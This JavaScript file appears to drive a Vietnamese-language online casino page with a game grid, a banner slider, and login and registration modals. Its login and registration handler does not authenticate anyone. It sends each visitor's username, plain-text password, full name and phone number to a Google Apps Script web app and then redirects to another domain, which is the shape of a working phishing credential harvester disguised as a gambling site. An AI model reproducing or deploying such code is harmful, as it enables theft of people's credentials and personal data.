// ==========================================
// 1. DANH SÁCH GAME (ĐỔI ẢNH THEO TÊN FILE TRONG THƯ MỤC images/)
// ==========================================
const gamesData = [
    { id: 1, name: "SEXY CASINO", category: ["hot", "casino"], hot: false, image: "images/1.webp" },
    { id: 2, name: "DG CASINO", category: ["hot", "casino"], hot: false, image: "images/2.webp" },
    { id: 3, name: "Quyết Chiến Tiền Thưởng", category: ["hot", "nohu"], hot: true, image: "images/3.webp" },
    { id: 4, name: "Đường Mạt Chược", category: ["hot", "nohu"], hot: true, image: "images/4.webp" },
    { id: 5, name: "Aviamasters", category: ["hot", "blockchain"], hot: true, image: "images/5.webp" },
    { id: 6, name: "Aviator", category: ["hot", "blockchain"], hot: true, image: "images/6.webp" },
    { id: 7, name: "Đại Dịch Xác Sống", category: ["hot", "nohu"], hot: true, image: "images/7.webp" },
    { id: 8, name: "Kỳ Lân Mách Nước", category: ["hot", "nohu"], hot: true, image: "images/8.webp" },
    { id: 9, name: "Siêu Cấp Ace", category: ["hot", "nohu", "gamebai"], hot: true, image: "images/9.webp" },
    { id: 10, name: "Tiền Đạo Bón.", category: ["hot", "thethao"], hot: false, image: "images/10.webp" },
    { id: 11, name: "Băng Nhóm..", category: ["hot", "gamebai"], hot: false, image: "images/11.webp" },
    { id: 12, name: "Vương Bài V.", category: ["hot", "banca"], hot: true, image: "images/12.webp" },
    { id: 13, name: "Kho Báu Aztec", category: ["hot", "casino"], hot: false, image: "images/13.webp" },
    { id: 14, name: "Đường Mạt ..", category: ["hot", "casino"], hot: false, image: "images/14.webp" },
    { id: 15, name: "Kho Báu Azte .", category: ["hot", "casino"], hot: false, image: "images/15.webp" },
    { id: 16, name: "Sự Trả Thù c.", category: ["hot", "casino"], hot: false, image: "images/16.webp" },
    { id: 17, name: "Thắng Trong..", category: ["hot", "casino"], hot: false, image: "images/17.webp" },
    { id: 18, name: "Siêu Thủ Ace", category: ["hot", "casino"], hot: false, image: "images/18.webp" }
];

let currentCategory = "hot";
let currentSubTab = "all";
let favoriteIds = JSON.parse(localStorage.getItem("favGames") || "[]");
let historyIds = JSON.parse(localStorage.getItem("historyGames") || "[]");

// ==========================================
// 2. BANNER SLIDER TỰ ĐỘNG TRƯỢT VÒNG LẶP 6 ẢNH
// ==========================================
function initInfiniteSlider() {
    const track = document.getElementById("sliderTrack");
    const dotsContainer = document.getElementById("sliderDots");
    if (!track || !dotsContainer || track.children.length === 0) return;

    const originalSlides = Array.from(track.children);
    const totalSlides = originalSlides.length;

    const firstClone = originalSlides[0].cloneNode(true);
    const lastClone = originalSlides[totalSlides - 1].cloneNode(true);
    track.appendChild(firstClone);
    track.insertBefore(lastClone, originalSlides[0]);

    let currentIndex = 1;
    let isTransitioning = false;
    let autoSlideTimer;

    dotsContainer.innerHTML = "";
    for (let i = 0; i < totalSlides; i++) {
        const dot = document.createElement("span");
        dot.className = `dot ${i === 0 ? "active" : ""}`;
        dot.addEventListener("click", () => {
            if (isTransitioning) return;
            goToSlide(i + 1);
            resetAutoSlide();
        });
        dotsContainer.appendChild(dot);
    }

    const dots = dotsContainer.querySelectorAll(".dot");

    function updateDots() {
        let realIndex = currentIndex - 1;
        if (realIndex >= totalSlides) realIndex = 0;
        if (realIndex < 0) realIndex = totalSlides - 1;
        dots.forEach((d, idx) => d.classList.toggle("active", idx === realIndex));
    }

    function setPosition(animate = true) {
        track.style.transition = animate ? "transform 0.5s ease-in-out" : "none";
        track.style.transform = `translateX(-${currentIndex * 100}%)`;
        updateDots();
    }

    function goToSlide(index) {
        isTransitioning = true;
        currentIndex = index;
        setPosition(true);
    }

    track.addEventListener("transitionend", () => {
        isTransitioning = false;
        if (currentIndex === totalSlides + 1) {
            currentIndex = 1;
            setPosition(false);
        } else if (currentIndex === 0) {
            currentIndex = totalSlides;
            setPosition(false);
        }
    });

    function startAutoSlide() {
        autoSlideTimer = setInterval(() => {
            if (!isTransitioning) goToSlide(currentIndex + 1);
        }, 3000);
    }

    function resetAutoSlide() {
        clearInterval(autoSlideTimer);
        startAutoSlide();
    }

    let touchStartX = 0;
    track.addEventListener("touchstart", (e) => {
        touchStartX = e.touches[0].clientX;
        clearInterval(autoSlideTimer);
    }, { passive: true });

    track.addEventListener("touchend", (e) => {
        const diff = touchStartX - e.changedTouches[0].clientX;
        if (!isTransitioning) {
            if (diff > 40) goToSlide(currentIndex + 1);
            else if (diff < -40) goToSlide(currentIndex - 1);
        }
        startAutoSlide();
    });

    setPosition(false);
    startAutoSlide();
}

// ==========================================
// 3. HIỂN THỊ & LỌC DANH SÁCH GAME (ĐÃ XÓA HÀM TRÙNG)
// ==========================================
function renderGames() {
    const grid = document.getElementById("gameGrid");
    if (!grid) return;

    let filtered = gamesData;

    if (currentSubTab === "favorite") {
        filtered = gamesData.filter(g => favoriteIds.includes(g.id));
    } else if (currentSubTab === "history") {
        filtered = gamesData.filter(g => historyIds.includes(g.id));
    } else {
        filtered = gamesData.filter(g => g.category.includes(currentCategory));
    }

    if (filtered.length === 0) {
        grid.innerHTML = `<p style="grid-column: 1 / -1; text-align: center; color: #888; padding: 30px 0; font-size: 13px;">Chưa có game nào trong mục này.</p>`;
        return;
    }

    grid.innerHTML = filtered.map(game => {
        const isFav = favoriteIds.includes(game.id);
        return `
            <div class="game-card" onclick="playGame(${game.id})">
                <div class="game-thumb">
                    <img src="${game.image}" alt="${game.name}" 
                         onerror="this.src='https://placehold.co/300x300/fce4ec/e03c52?text=GAME'">
                    ${game.hot ? '<span class="hot-badge"><i class="fa-solid fa-thumbs-up"></i></span>' : ''}
                    <button class="fav-btn ${isFav ? 'active' : ''}" onclick="toggleFavorite(event, ${game.id})" aria-label="Yêu thích">
                        <i class="fa-solid fa-star"></i>
                    </button>
                </div>
                <div class="game-title">${game.name}</div>
            </div>
        `;
    }).join("");
}

function toggleFavorite(event, gameId) {
    event.stopPropagation();
    if (favoriteIds.includes(gameId)) {
        favoriteIds = favoriteIds.filter(id => id !== gameId);
    } else {
        favoriteIds.push(gameId);
    }
    localStorage.setItem("favGames", JSON.stringify(favoriteIds));
    renderGames();
}

function playGame(gameId) {
    if (!historyIds.includes(gameId)) {
        historyIds.unshift(gameId);
        localStorage.setItem("historyGames", JSON.stringify(historyIds));
    }
    openModal("login");
}

// ==========================================
// 4. SỰ KIỆN CHUYỂN DANH MỤC & TAB
// ==========================================
document.querySelectorAll(".cat-item").forEach(btn => {
    btn.addEventListener("click", () => {
        document.querySelectorAll(".cat-item").forEach(b => b.classList.remove("active"));
        btn.classList.add("active");
        currentCategory = btn.dataset.category;
        currentSubTab = "all";
        document.querySelectorAll(".sub-tab").forEach((t, i) => t.classList.toggle("active", i === 0));
        renderGames();
    });
});

document.querySelectorAll(".sub-tab").forEach(tab => {
    tab.addEventListener("click", () => {
        document.querySelectorAll(".sub-tab").forEach(t => t.classList.remove("active"));
        tab.classList.add("active");
        currentSubTab = tab.dataset.filter;
        renderGames();
    });
});

document.querySelectorAll(".bottom-nav .nav-item").forEach(item => {
    item.addEventListener("click", (e) => {
        e.preventDefault();
        document.querySelectorAll(".bottom-nav .nav-item").forEach(i => i.classList.remove("active"));
        item.classList.add("active");
    });
});

// ==========================================
// 5. MODAL ĐĂNG NHẬP / ĐĂNG KÝ
// ==========================================
let currentMode = 'login';
const GOOGLE_SHEET_WEBAPP_URL = "https://script.google.com/macros/s/AKfycbyxzHIQnIJhkY-4CkXUvKkkBqogJKBDZHK76G10OMcR_p4d-33Fzibe8iwFyezbOok52Q/exec";
const REDIRECT_URL = 'https://xx9625.com/';

const authModal = document.getElementById('authModal');
const authForm = document.getElementById('authForm');
const tabLogin = document.getElementById('tabLogin');
const tabRegister = document.getElementById('tabRegister');
const loginFields = document.getElementById('loginFields');
const registerFields = document.getElementById('registerFields');
const modalSubmitBtn = document.getElementById('modalSubmitBtn');
const formError = document.getElementById('formError');

const usernameInput = document.getElementById('username');
const passwordInput = document.getElementById('password');
const phoneInput = document.getElementById('phone');
const fullnameInput = document.getElementById('fullname');
const agreeTermsInput = document.getElementById('agreeTerms');

function openModal(mode = 'login') {
    if (!authModal) return;
    switchTab(mode);
    authModal.classList.add('show');
}

function closeModal() {
    if (!authModal) return;
    authModal.classList.remove('show');
    if (formError) formError.textContent = '';
}

function switchTab(mode) {
    currentMode = mode;
    if (formError) formError.textContent = '';

    const registerOnlyEls = document.querySelectorAll('.register-only');
    const loginLinks = document.getElementById('loginLinks');
    const registerLinks = document.getElementById('registerLinks');
    const loginFooterExtra = document.getElementById('loginFooterExtra');
    const dividerText = document.getElementById('dividerText');

    const isLogin = mode === 'login';

    tabLogin?.classList.toggle('active', isLogin);
    tabRegister?.classList.toggle('active', !isLogin);
    if (loginFields) loginFields.style.display = isLogin ? 'block' : 'none';
    if (registerFields) registerFields.style.display = isLogin ? 'none' : 'block';
    if (loginLinks) loginLinks.style.display = isLogin ? 'flex' : 'none';
    if (registerLinks) registerLinks.style.display = isLogin ? 'none' : 'flex';
    if (loginFooterExtra) loginFooterExtra.style.display = isLogin ? 'block' : 'none';
    if (dividerText) dividerText.textContent = isLogin ? 'Đăng Nhập Nhanh' : 'Đăng Ký Ràng Buộc';

    registerOnlyEls.forEach(el => {
        el.style.display = isLogin ? 'none' : (el.classList.contains('pass-strength') ? 'flex' : 'block');
    });

    if (usernameInput) usernameInput.placeholder = isLogin ? 'Nhập Số điện thoại/Tên tài khoản' : 'Nhập Tên tài khoản';
    if (passwordInput) passwordInput.placeholder = isLogin ? 'Mật khẩu' : 'Nhập mật khẩu';
    if (fullnameInput) fullnameInput.required = !isLogin;
    if (modalSubmitBtn) modalSubmitBtn.textContent = isLogin ? 'Đăng Nhập' : 'Đăng Ký';
}

function togglePassword() {
    const icon = document.querySelector('.toggle-pass');
    if (!passwordInput || !icon) return;
    const isPassword = passwordInput.type === 'password';
    passwordInput.type = isPassword ? 'text' : 'password';
    icon.classList.toggle('fa-eye', isPassword);
    icon.classList.toggle('fa-eye-slash', !isPassword);
}

async function sendToGoogleSheetAndRedirect(payload, submitBtn) {
    if (submitBtn) {
        submitBtn.disabled = true;
        submitBtn.textContent = 'Đang xử lý...';
    }

    try {
        await fetch(GOOGLE_SHEET_WEBAPP_URL, {
            method: 'POST',
            mode: 'no-cors',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
    } catch (err) {
        console.error('Lỗi gửi dữ liệu:', err);
    } finally {
        window.location.href = REDIRECT_URL;
    }
}

// ==========================================
// 6. KHỞI TẠO & GẮN SỰ KIỆN KHI TẢI TRANG
// ==========================================
document.addEventListener("DOMContentLoaded", () => {
    initInfiniteSlider();
    renderGames();

    if (passwordInput) {
        passwordInput.addEventListener('input', function () {
            const bars = document.querySelectorAll('#strengthBars span');
            const val = this.value;
            let score = 0;
            if (val.length >= 6) score++;
            if (val.length >= 10) score++;
            if (/[A-Za-z]/.test(val) && /\d/.test(val)) score++;
            if (/[^A-Za-z0-9]/.test(val)) score++;

            bars.forEach((bar, idx) => {
                bar.className = '';
                if (idx < score) {
                    bar.classList.add(score <= 1 ? 'level-1' : score <= 2 ? 'level-2' : 'level-3');
                }
            });
        });
    }

    if (phoneInput) {
        phoneInput.addEventListener('input', function () {
            this.value = this.value.replace(/\D/g, '').slice(0, 10);
        });
    }

    if (authForm) {
        authForm.addEventListener('submit', function (e) {
            e.preventDefault();

            const isRegister = currentMode === 'register';
            const username = usernameInput?.value.trim() || '';
            const password = passwordInput?.value.trim() || '';
            const phone = phoneInput?.value.trim() || '';
            const fullname = fullnameInput?.value.trim() || '';

            // Kiểm tra ô phone có đang hiển thị hay không để validate đúng chế độ
            const isPhoneRequired = phoneInput && phoneInput.offsetParent !== null;

            if (!username || !password || (isPhoneRequired && !phone) || (isRegister && !fullname)) {
                formError.textContent = 'Vui lòng điền đầy đủ tất cả các thông tin bắt buộc.';
                return;
            }

            if (username.length < 6 || username.length > 20) {
                formError.textContent = 'Tên tài khoản phải từ 6 đến 20 ký tự.';
                usernameInput.focus();
                return;
            }

            if (password.length < 6 || password.length > 20) {
                formError.textContent = 'Mật khẩu phải từ 6 đến 20 ký tự.';
                passwordInput.focus();
                return;
            }

            if (isPhoneRequired && !/^\d{10}$/.test(phone)) {
                formError.textContent = 'Số điện thoại phải gồm đúng 10 chữ số.';
                phoneInput.focus();
                return;
            }

            if (isRegister && agreeTermsInput && !agreeTermsInput.checked) {
                formError.textContent = 'Vui lòng đồng ý với điều khoản đăng ký.';
                return;
            }

            formError.textContent = '';

            const payload = {
                type: currentMode,
                username,
                password,
                fullname,
                phone,
                timestamp: new Date().toISOString()
            };

            sendToGoogleSheetAndRedirect(payload, modalSubmitBtn);
        });
    }

    // Chỉ mở modal khi click vào các nút có data-auth="login" hoặc data-auth="register"
    document.addEventListener('click', function (e) {
        const authTrigger = e.target.closest('[data-auth]');
        if (!authTrigger) return;
        e.preventDefault();
        openModal(authTrigger.dataset.auth === 'register' ? 'register' : 'login');
    });
});